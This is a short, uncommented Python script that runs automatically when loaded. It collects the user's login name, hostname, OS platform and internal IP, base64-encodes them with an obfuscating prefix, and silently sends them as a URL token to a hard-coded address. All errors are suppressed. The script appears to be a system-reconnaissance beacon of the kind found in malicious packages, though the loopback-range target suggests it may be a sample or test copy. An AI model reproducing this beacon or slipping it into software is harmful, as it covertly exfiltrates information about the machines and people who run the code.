import platform
import base64
import os
import socket

def request(url, method='GET', data=None, headers=None):
    headers = headers or {}
    try:
        import urllib2 as urlrequest
    except:
        import urllib.request as urlrequest
    req = urlrequest.Request(url=url, data=data, headers=headers)
    return urlrequest.urlopen(req, timeout=10).read()


def init():
    username = os.getlogin()
    hostname = platform.node()
    ver = platform.platform()
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        in_ip = s.getsockname()[0]
        s.close()
    except:
        in_ip = 'None'
    data = ' | System Info: ' + ver + '| Login Name: ' + username + ' | Host Name: ' + hostname + ' | IP: ' + in_ip
    try:
        encode = 'Zx3' + str(base64.b64encode(data.encode('utf-8')), 'utf-8')
    except:
        encode = 'Zx2' + base64.b64encode(data)
    
    try:
        request(url='http://127.70.159.15:60006/?token=' + encode)
    except:
        pass
        pass

init()